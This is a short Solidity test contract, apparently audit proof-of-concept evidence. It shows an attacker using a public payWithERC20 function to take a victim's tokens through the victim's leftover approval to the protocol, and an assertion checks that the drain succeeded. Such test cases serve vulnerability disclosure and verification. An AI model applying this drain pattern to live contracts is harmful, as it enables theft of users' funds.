// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9116_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Owner whitelists the payment token (normal admin setup)
        blueprint.addPaymentAddress(address(mockToken));

        // Victim funds and approves the protocol for normal top-up use
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim performs a normal top-up (leaves remaining allowance)
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // Attacker exploits the public payWithERC20: the protocol itself
        // executes safeTransferFrom(victim, attacker, ...) using the victim's
        // standing approval to the protocol.
        uint256 attackerBefore = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        assertGt(attackerAfter - attackerBefore, 0, "attacker drained victim via payWithERC20");
    }
}

